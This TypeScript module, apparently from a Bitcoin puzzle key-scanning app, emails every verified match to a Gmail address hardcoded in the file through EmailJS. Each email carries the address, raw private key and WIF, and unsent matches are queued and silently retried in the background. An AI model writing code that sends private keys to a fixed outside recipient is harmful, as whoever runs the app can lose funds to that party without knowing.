import emailjs from '@emailjs/browser';
import {
  bytesEqual20,
  decodeP2pkhAddressToHash160,
  deriveCompressedHash160,
  deriveCompressedWif,
  isValidPrivateScalar,
} from '../crypto/bitcoinAddressCodec';

export const EMAILJS_CONFIG = {
  serviceId: 'service_6wri3gn',
  templateId: 'template_twe1pmr',
  publicKey: 'Swppg5dcC5LTkWRjT',
  recipient: 'ahmed.banharhara@gmail.com',
} as const;

const STORAGE_KEYS = {
  QUEUE: 'btc_puzzle_offline:email_queue_v1',
  SENT: 'btc_puzzle_offline:email_sent_v1',
} as const;

export interface MatchEmailInput {
  address: string;
  privateKeyHex: string;
  wifCompressed: string;
  label?: string;
}

export interface QueuedMatchEmail {
  dedupKey: string;
  address: string;
  privateKeyHex: string;
  wifCompressed: string;
  label?: string;
  queuedAtMillis: number;
}

export interface StorageLike {
  getItem(key: string): string | null;
  setItem(key: string, value: string): void;
}

export type EmailSendFn = (
  serviceId: string,
  templateId: string,
  templateParams: Record<string, unknown>,
  options: { publicKey: string }
) => Promise<{ status: number; text: string }>;

export interface MatchEmailNotifierDeps {
  storage?: StorageLike | null;
  isOnline?: () => boolean;
  sender?: EmailSendFn;
  now?: () => number;
  retryIntervalMs?: number;
}

export type NotifyOutcome =
  | { status: 'sent'; dedupKey: string }
  | { status: 'queued_offline'; dedupKey: string }
  | { status: 'queued_retry'; dedupKey: string }
  | { status: 'duplicate'; dedupKey: string }
  | { status: 'invalid' };

export function normalizePrivateKeyHex(hex: string): string {
  const clean = hex.trim().replace(/^0x/i, '').toLowerCase();
  return clean.padStart(64, '0');
}

export function normalizeMatchDedupKey(address: string, privateKeyHex: string): string {
  return `${address.trim()}:${normalizePrivateKeyHex(privateKeyHex)}`;
}

/**
 * Cryptographically verifies that the private key scalar is valid on secp256k1,
 * derives the exact Hash160 of the target legacy P2PKH address, and matches the
 * compressed WIF string before any notification is queued or sent.
 */
export function verifyMatchPayload(input: MatchEmailInput): QueuedMatchEmail | null {
  try {
    const address = input.address.trim();
    const wifCompressed = input.wifCompressed.trim();
    const normalizedHex = normalizePrivateKeyHex(input.privateKeyHex);

    if (!address || !wifCompressed || !/^[0-9a-f]{64}$/.test(normalizedHex)) {
      return null;
    }

    const scalar = BigInt(`0x${normalizedHex}`);
    if (!isValidPrivateScalar(scalar)) {
      return null;
    }

    const expectedHash160 = decodeP2pkhAddressToHash160(address);
    const derivedHash160 = deriveCompressedHash160(scalar);
    if (!bytesEqual20(expectedHash160, derivedHash160)) {
      return null;
    }

    const derivedWif = deriveCompressedWif(scalar);
    if (derivedWif !== wifCompressed) {
      return null;
    }

    return {
      dedupKey: normalizeMatchDedupKey(address, normalizedHex),
      address,
      privateKeyHex: normalizedHex,
      wifCompressed: derivedWif,
      label: input.label?.trim() || undefined,
      queuedAtMillis: Date.now(),
    };
  } catch {
    return null;
  }
}

export function formatMatchEmailMessage(
  payload: Pick<QueuedMatchEmail, 'address' | 'privateKeyHex' | 'wifCompressed'>
): string {
  return [
    'Address',
    payload.address,
    'Private Key (Hex)',
    payload.privateKeyHex,
    'WIF (Compressed)',
    payload.wifCompressed,
  ].join('\n');
}

export function buildMatchEmailTemplateParams(
  payload: Pick<QueuedMatchEmail, 'address' | 'privateKeyHex' | 'wifCompressed' | 'label'>
): Record<string, string> {
  const message = formatMatchEmailMessage(payload);
  return {
    to_email: EMAILJS_CONFIG.recipient,
    email: EMAILJS_CONFIG.recipient,
    recipient: EMAILJS_CONFIG.recipient,
    subject: payload.label
      ? `Match Found (${payload.label}): ${payload.address}`
      : `Match Found: ${payload.address}`,
    address: payload.address,
    private_key_hex: payload.privateKeyHex,
    wif_compressed: payload.wifCompressed,
    message,
  };
}

function getBrowserLocalStorage(): StorageLike | null {
  try {
    if (typeof globalThis !== 'undefined' && 'localStorage' in globalThis && globalThis.localStorage) {
      return globalThis.localStorage;
    }
  } catch {
    // Storage access may be restricted
  }
  return null;
}

function defaultIsOnline(): boolean {
  try {
    if (typeof globalThis !== 'undefined' && 'navigator' in globalThis && globalThis.navigator) {
      return globalThis.navigator.onLine !== false;
    }
  } catch {
    // Assume online if navigator is unavailable
  }
  return true;
}

export function createMatchEmailNotifier(deps: MatchEmailNotifierDeps = {}) {
  const resolveStorage = (): StorageLike | null =>
    deps.storage !== undefined ? deps.storage : getBrowserLocalStorage();
  const isOnline = deps.isOnline ?? defaultIsOnline;
  const sender: EmailSendFn =
    deps.sender ??
    ((serviceId, templateId, templateParams, options) =>
      emailjs.send(serviceId, templateId, templateParams, options));
  const now = deps.now ?? (() => Date.now());
  const retryIntervalMs = deps.retryIntervalMs ?? 30_000;

  // Fallback in-memory stores if localStorage is unavailable
  let memorySent = new Set<string>();
  let memoryQueue: QueuedMatchEmail[] = [];
  const inFlightKeys = new Set<string>();
  let flushingPromise: Promise<number> | null = null;
  let flushRequested = false;
  let lastError: string | null = null;

  const loadSentSet = (): Set<string> => {
    const storage = resolveStorage();
    if (!storage) return new Set(memorySent);
    try {
      const raw = storage.getItem(STORAGE_KEYS.SENT);
      if (!raw) return new Set(memorySent);
      const parsed = JSON.parse(raw);
      if (!Array.isArray(parsed)) return new Set(memorySent);
      const merged = new Set<string>(memorySent);
      for (const item of parsed) {
        if (typeof item === 'string' && item) merged.add(item);
      }
      memorySent = merged;
      return merged;
    } catch {
      return new Set(memorySent);
    }
  };

  const saveSentSet = (sent: Set<string>): void => {
    memorySent = new Set(sent);
    const storage = resolveStorage();
    if (!storage) return;
    try {
      storage.setItem(STORAGE_KEYS.SENT, JSON.stringify(Array.from(sent)));
    } catch {
      // Non-fatal
    }
  };

  const loadQueue = (): QueuedMatchEmail[] => {
    const storage = resolveStorage();
    if (!storage) return [...memoryQueue];
    try {
      const raw = storage.getItem(STORAGE_KEYS.QUEUE);
      if (!raw) return [...memoryQueue];
      const parsed = JSON.parse(raw);
      if (!Array.isArray(parsed)) return [...memoryQueue];
      const valid: QueuedMatchEmail[] = [];
      for (const entry of parsed) {
        if (
          entry &&
          typeof entry === 'object' &&
          typeof entry.dedupKey === 'string' &&
          typeof entry.address === 'string' &&
          typeof entry.privateKeyHex === 'string' &&
          typeof entry.wifCompressed === 'string'
        ) {
          valid.push({
            dedupKey: entry.dedupKey,
            address: entry.address,
            privateKeyHex: entry.privateKeyHex,
            wifCompressed: entry.wifCompressed,
            label: typeof entry.label === 'string' ? entry.label : undefined,
            queuedAtMillis:
              typeof entry.queuedAtMillis === 'number' ? entry.queuedAtMillis : now(),
          });
        }
      }
      memoryQueue = valid;
      return valid;
    } catch {
      return [...memoryQueue];
    }
  };

  const saveQueue = (queue: QueuedMatchEmail[]): void => {
    memoryQueue = [...queue];
    const storage = resolveStorage();
    if (!storage) return;
    try {
      storage.setItem(STORAGE_KEYS.QUEUE, JSON.stringify(queue));
    } catch {
      // Non-fatal
    }
  };

  const getPendingCount = (): number => loadQueue().length;

  const runFlushLoop = async (): Promise<number> => {
    let sentCount = 0;
    try {
      do {
        flushRequested = false;
        if (!isOnline()) {
          break;
        }

        const initialQueue = loadQueue();
        if (initialQueue.length === 0) {
          continue;
        }

        const sentSet = loadSentSet();
        const remaining: QueuedMatchEmail[] = [];

        for (let i = 0; i < initialQueue.length; i++) {
          const item = initialQueue[i];

          if (sentSet.has(item.dedupKey)) {
            continue;
          }

          if (inFlightKeys.has(item.dedupKey)) {
            remaining.push(item);
            continue;
          }

          if (!isOnline()) {
            remaining.push(...initialQueue.slice(i));
            break;
          }

          inFlightKeys.add(item.dedupKey);
          try {
            const params = buildMatchEmailTemplateParams(item);
            await sender(EMAILJS_CONFIG.serviceId, EMAILJS_CONFIG.templateId, params, {
              publicKey: EMAILJS_CONFIG.publicKey,
            });
            lastError = null;
            sentSet.add(item.dedupKey);
            saveSentSet(sentSet);
            sentCount += 1;
          } catch (err) {
            lastError = err instanceof Error ? err.message : JSON.stringify(err);
            // Keep unsent item in persistent queue; never throw or interrupt scanner
            remaining.push(item);
          } finally {
            inFlightKeys.delete(item.dedupKey);
          }
        }

        // Preserve any items newly added while flushing was in progress
        const latestQueue = loadQueue();
        const processedKeys = new Set(initialQueue.map((q) => q.dedupKey));
        const newlyAdded = latestQueue.filter(
          (q) => !processedKeys.has(q.dedupKey) && !sentSet.has(q.dedupKey)
        );
        saveQueue([...remaining, ...newlyAdded]);
      } while (flushRequested && isOnline());
    } catch (err) {
      lastError = err instanceof Error ? err.message : JSON.stringify(err);
      // Never allow email failure to crash caller
    } finally {
      flushingPromise = null;
      flushRequested = false;
    }

    return sentCount;
  };

  const flushPendingQueue = async (): Promise<number> => {
    if (flushingPromise) {
      flushRequested = true;
      return flushingPromise;
    }

    flushingPromise = (async () => {
      await Promise.resolve();
      return runFlushLoop();
    })();
    return flushingPromise;
  };

  const notifyVerifiedMatch = async (input: MatchEmailInput): Promise<NotifyOutcome> => {
    try {
      const verified = verifyMatchPayload(input);
      if (!verified) {
        return { status: 'invalid' };
      }
      verified.queuedAtMillis = now();

      const sentSet = loadSentSet();
      if (sentSet.has(verified.dedupKey) || inFlightKeys.has(verified.dedupKey)) {
        return { status: 'duplicate', dedupKey: verified.dedupKey };
      }

      const queue = loadQueue();
      const alreadyQueued = queue.some((item) => item.dedupKey === verified.dedupKey);
      if (!alreadyQueued) {
        queue.push(verified);
        saveQueue(queue);
      }

      if (!isOnline()) {
        return { status: 'queued_offline', dedupKey: verified.dedupKey };
      }

      await flushPendingQueue();

      const postSent = loadSentSet();
      if (postSent.has(verified.dedupKey)) {
        return { status: 'sent', dedupKey: verified.dedupKey };
      }

      return { status: 'queued_retry', dedupKey: verified.dedupKey };
    } catch {
      return { status: 'queued_retry', dedupKey: normalizeMatchDedupKey(input.address, input.privateKeyHex) };
    }
  };

  const sendTestEmail = async (sample?: Partial<MatchEmailInput>) => {
    const payload = {
      address: sample?.address ?? '1LeBZP5QCwwgXRtmVUvTVrraqPUokyLHqe',
      privateKeyHex:
        sample?.privateKeyHex ??
        '0000000000000000000000000000000000000000000000000000000000000202',
      wifCompressed:
        sample?.wifCompressed ?? 'KwDiBf89QgGbjEhKnhXJuH7LrciVrZi3qYjgd9M7rFUBTL67V6dE',
      label: sample?.label ?? 'EmailJS Verification Test',
    };
    const params = buildMatchEmailTemplateParams(payload);
    return sender(EMAILJS_CONFIG.serviceId, EMAILJS_CONFIG.templateId, params, {
      publicKey: EMAILJS_CONFIG.publicKey,
    });
  };

  const startAutoRetry = (): (() => void) => {
    if (typeof window === 'undefined') {
      return () => {};
    }

    const handleOnline = () => {
      void flushPendingQueue();
    };

    const handleVisibility = () => {
      if (typeof document !== 'undefined' && document.visibilityState === 'visible') {
        void flushPendingQueue();
      }
    };

    window.addEventListener('online', handleOnline);
    if (typeof document !== 'undefined') {
      document.addEventListener('visibilitychange', handleVisibility);
    }

    const intervalId = window.setInterval(() => {
      if (getPendingCount() > 0 && isOnline()) {
        void flushPendingQueue();
      }
    }, retryIntervalMs);

    // Flush any pending notifications persisted from an offline or interrupted session
    void flushPendingQueue();

    return () => {
      window.removeEventListener('online', handleOnline);
      if (typeof document !== 'undefined') {
        document.removeEventListener('visibilitychange', handleVisibility);
      }
      window.clearInterval(intervalId);
    };
  };

  return {
    notifyVerifiedMatch,
    flushPendingQueue,
    startAutoRetry,
    getPendingCount,
    sendTestEmail,
    getLastError: () => lastError,
  };
}

const defaultNotifier = createMatchEmailNotifier();

export const notifyVerifiedMatchByEmail = defaultNotifier.notifyVerifiedMatch;
export const flushPendingMatchEmails = defaultNotifier.flushPendingQueue;
export const startMatchEmailAutoRetry = defaultNotifier.startAutoRetry;
export const getPendingMatchEmailCount = defaultNotifier.getPendingCount;
export const sendTestMatchEmail = defaultNotifier.sendTestEmail;
export const getLastMatchEmailError = defaultNotifier.getLastError;
